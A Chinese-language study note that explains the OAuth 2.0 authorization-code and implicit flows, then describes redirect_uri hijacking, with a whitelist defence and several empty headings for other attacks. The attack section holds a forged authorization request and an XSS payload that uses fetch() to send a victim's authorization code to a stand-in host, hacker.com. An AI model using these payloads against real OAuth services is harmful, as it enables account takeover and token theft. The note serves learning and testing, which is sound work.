---
created: 2025-07-20T17:53
updated: 2026-12-05T23:26
---
# 前置知识

OAuth 2.0 最初是作为在应用程序之间共享特定数据访问权限的一种方式而开发的。它的工作原理是定义三个不同方（即客户端应用程序、资源所有者和 OAuth 服务提供商）之间的一系列交互

- 客户端应用程序
  想要访问用户数据的网站或网络应用程序
- 资源所有者
  客户端应用程序想要访问其数据的用户
- OAuth 服务提供商
  控制用户数据及其访问权限的网站或应用程序。他们通过提供与授权服务器和资源服务器交互的 API 来支持 OAuth

实际的OAuth 流程可以通过多种不同的方式实现。这些方式被称为 OAuth“流程”或“授权类型”，授权类型确定OAuth流程中涉及的确切步骤顺序，授予类型还会影响客户端应用程序在每个阶段与OAuth服务的通信方式，包括访问令牌的发送方式，所以，授权类型也被称为OAuth流，在客户端应用程序开始流程之前必须配置OAuth服务为特定的授权类型，并将要使用的授权类型包含在初始授权请求中

### 授权码授权类型

1. 授权请求（客户端 → OAuth）
   客户端向OAuth服务的/authorization端点发送请求以获取指定用户数据的访问权限

   ```
   GET /authorization?client_id=12345&redirect_uri=https://client-app.com/callback&response_type=code&scope=openid%20profile&state=ae13d489bd00e3c24 HTTP/1.1
   Host: oauth-authorization-server.com
   ```

   `client_id`：强制参数，包含客户端应用程序的唯一标识符
   `redirect_uri`：将授权码发送到客户端应用程序时浏览器会被重定向到其指定的URI 也被称为`回调URI`或`回调端点`，该参数使用频率很高
   `response_type`：指定客户端应用程序期望的响应类型，对于授权码授权类型对应的值为code
   `scope`：指定客户端应用程序要访问用户数据的哪个子集，其值可以是`OAuth提供程序设置的自定义值`，也可以是`OpenID Connect规范定义的标准化范围`
   `state`：与客户端应用程序的当前会话相关的唯一的不可预测的值，该参数还充当客户端应用程序CSRF令牌的形式

2. 用户登录并处理请求（OAuth → 资源所有者）
   授权服务器收到初始请求后会将用户重定向到登录页面（如下），该页面会提示他们登录OAuth提供程序的账户，通常为社交账号，然后会向用户提供客户端应用程序要访问的数据列表，用户可以选择是否同意此访问，值得注意的是一旦用户同意了访问的范围，在会话有效期内会自动完成该步骤

   ```
   HTTP/1.1 302 Found
   Location: https://client-app.com/callback?code=a1b2c3d4e5f6g7h8&state=ae13d489bd00e3c24
   ```

3. 授权码发放（客户端 → OAuth）
   如果用户同意请求的访问，浏览器会自动向`Location头中指定的那个URL`发送一个新的GET请求，`授权服务器通过这种方式好让客户端从URL中提取出授权码code`，像这样：

   ```
   GET /callback?code=a1b2c3d4e5f6g7h8&state=ae13d489bd00e3c24 HTTP/1.1
   Host: client-app.com
   ```

   `code`：授权服务器生成并发送给客户端的授权码，其值有时也可与state参数值相同

4. 访问令牌请求（客户端 → OAuth）

   客户端应用程序接收到`授权代码`就需要将其交换为`访问令牌(Access Token)`，它向OAuth服务的/token端点发送一个服务器到服务器的POST请求，从那时起所有通信都发生在一个安全的后台通道中，因此攻击者通常无法观察或控制通信

   ```
   POST /token HTTP/1.1
   Host: oauth-authorization-server.com
   …
   client_id=12345&client_secret=SECRET&redirect_uri=https://client-app.com/callback&grant_type=authorization_code&code=a1b2c3d4e5f6g7h8
   ```

   `client_secret`：客户端应用程序必须通过包括在向OAuth服务注册时分配的密钥来对自己进行身份验证
   `grant_type`：用于确保新端点知道客户端应用程序要使用哪种授予类型，在这种情况下应该将其设置为authorization_code，取决于在授权请求时发送的response_type参数的值

5. 同意访问令牌（OAuth → 客户端）
   OAuth服务将验证Access Token请求，如果一切如预期进行则服务器通过向客户端应用程序授予具有所请求作用域的accesstoken来进行响应

   ```
   {
       "access_token": "z0y9x8w7v6u5",
       "token_type": "Bearer",
       "expires_in": 3600,
       "scope": "openid profile",
       …
   }
   ```

   `access_token`：访问令牌
   `token_type`：访问令牌的类型，`Bearer` (不记名令牌) 是最常见的类型
   `expires_in`：访问令牌的有效期

6. API接口调用（客户端 → OAuth）
   客户端应用程序有了Access Code后就可以从资源服务器获取用户的数据了，它可以对OAuth服务的/userinfo端点进行API调用，accessToekn一般在"Authorization：Bearer"头中提交以证明客户端应用程序具有访问此数据的权限

   ```
   GET /userinfo HTTP/1.1
   Host: oauth-resource-server.com
   Authorization: Bearer z0y9x8w7v6u5
   ```

7. 资源访问（OAuth → 客户端）
   资源服务器需要验证token是否有效以及它是否属于当前客户端应用程序，如果是则通过发送所请求的资源，随后基于访问令牌的范围的用户数据来进行响应

   ```
   {
       "username":"carlos",
       "email":"carlos@carlos-montoya.net",
       …
   }
   ```

### 隐式授权类型

1. 授权请求（客户端 → OAuth）
   隐式流的启动方式与授权代码流大致相同，唯一的区别是参数response_type的值必须设置为token

   ```
   GET /authorization?client_id=12345&redirect_uri=https://client-app.com/callback&response_type=token&scope=openid%20profile&state=ae13d489bd00e3c24 HTTP/1.1
   Host: oauth-authorization-server.com
   ```

2. 用户登录并处理请求（OAuth → 客户端）

   ```
   HTTP/1.1 302 Found
   Location: https://client-app.com/callback#access_token=z0y9x8w7v6u5&token_type=Bearer&expires_in=5000&scope=openid%20profile&state=ae13d489bd00e3c24
   ```

3. 获取访问令牌（客户端 → OAuth）
   如果用户同意所请求的访问，OAuth服务将用户的浏览器重定向到授权请求中指定的redirect_uri，但是它`不会发送包含授权代码的查询参数，而是将访问令牌和其他特定于令牌的数据作为URL片段发送`，而由于访问令牌以URL片段的形式发送，因此它永远不会直接发送到客户端应用程序，相反客户端应用程序`必须使用合适的脚本来提取片段并存储`它

   ```
   GET /callback#access_token=z0y9x8w7v6u5&token_type=Bearer&expires_in=5000&scope=openid%20profile&state=ae13d489bd00e3c24 HTTP/1.1
   Host: client-app.com
   ```

   `#...`：之后的部分就是包含访问令牌的 URL 片段

4. API接口调用（客户端 → OAuth）
   客户端应用程序成功地从URL片段中提取访问令牌后就可以使用它对OAuth服务的/userinfo端点进行API调用，此过程通过浏览器实现

   ```
   GET /userinfo HTTP/1.1
   Host: oauth-resource-server.com
   Authorization: Bearer z0y9x8w7v6u5
   ```

5. 资源访问（OAuth → 客户端）
   资源所有者验证令牌是否有效，有效则根据访问令牌关联的作用域scope发送请求的资源（即用户的数据），客户端应用程序在获取到这些用户数据后，会利用这些数据来识别用户，并在自己的应用程序内部为该用户创建一个“已登录”或“已认证”的状态

   ```
   {
       "username":"carlos",
       "email":"carlos@carlos-montoya.net"
   }
   ```

# 利用方式

## 一、回调URI劫持

### 原理

问题出现在授权请求中，当授权服务器不对redirect_uri做任何限制时，攻击者可以通过伪造重定向地址让受害者点击以此获取受害者的授权码

```
GET /authorization?client_id=12345&redirect_uri=https://hacker.com/getcode&response_type=code&scope=openid%20profile&state=ae13d489bd00e3c24 HTTP/1.1
Host: oauth-authorization-server.com
```

`https://hacker.com/getcode`：这是攻击者搭建的获取授权码的网站
使用授权码构造获取访问令牌的数据包

```
POST /token HTTP/1.1
Host: oauth-authorization-server.com
…
client_id=12345&client_secret=SECRET&redirect_uri=https://client-app.com/callback&grant_type=authorization_code&code=<受害者的授权码>
```

使用授权服务器返回的访问令牌替换数据包中的访问令牌即可接管账号

```
GET /userinfo HTTP/1.1
Host: oauth-resource-server.com
Authorization: Bearer <受害者的访问令牌>
```

### 挖掘思路/漏洞点

修改参数回调URI/回调端点的值为其他可访问的地址，查看网站是否做出限制

### 防御

对回调URI/回调端点的值做白名单限制，指定仅可访问的地址

### Bypass

如果授权回调URI中的域名进行了白名单限制，但没有要求对子域名和参数强制要求精确匹配预注册的完整URI，可以尝试利用存在XSS的子域名进行跳转到伪造地址
比如`https://vulnerable.client-app.com`是存在XSS漏洞的目标下的一个子域，参数q存在XSS漏洞，访问该链接`https://vulnerable.client-app.com/search?q=<script>alert('XSS')</script>`会弹窗，构造payload在子域名中让受害者点击：

```
https://oauth-authorization-server.com/authorize?
client_id=12345&
redirect_uri=https://vulnerable.client-app.com/search?q=%3Cscript%3Efetch('https://hacker.com/log%3Fgetcode%3D' + new URLSearchParams(window.location.search).get('code'))%3B%3C/script%3E&
response_type=code&
scope=openid%20profile&
state=random_state_string
```

浏览器重定向链接，这段JS代码意思是获取code的内容发送到攻击者的服务器上

```
https://vulnerable.client-app.com/search?q=<script>fetch('https://hacker.com/log?getcode=' + new URLSearchParams(window.location.search).get('code'));</script>&code=<受害者的授权码>&state=random_state_string
```

## 二、state参数缺失/无效造成CSRF

## 三、访问令牌复用、不过期

## 四、未受保护的动态客户端注册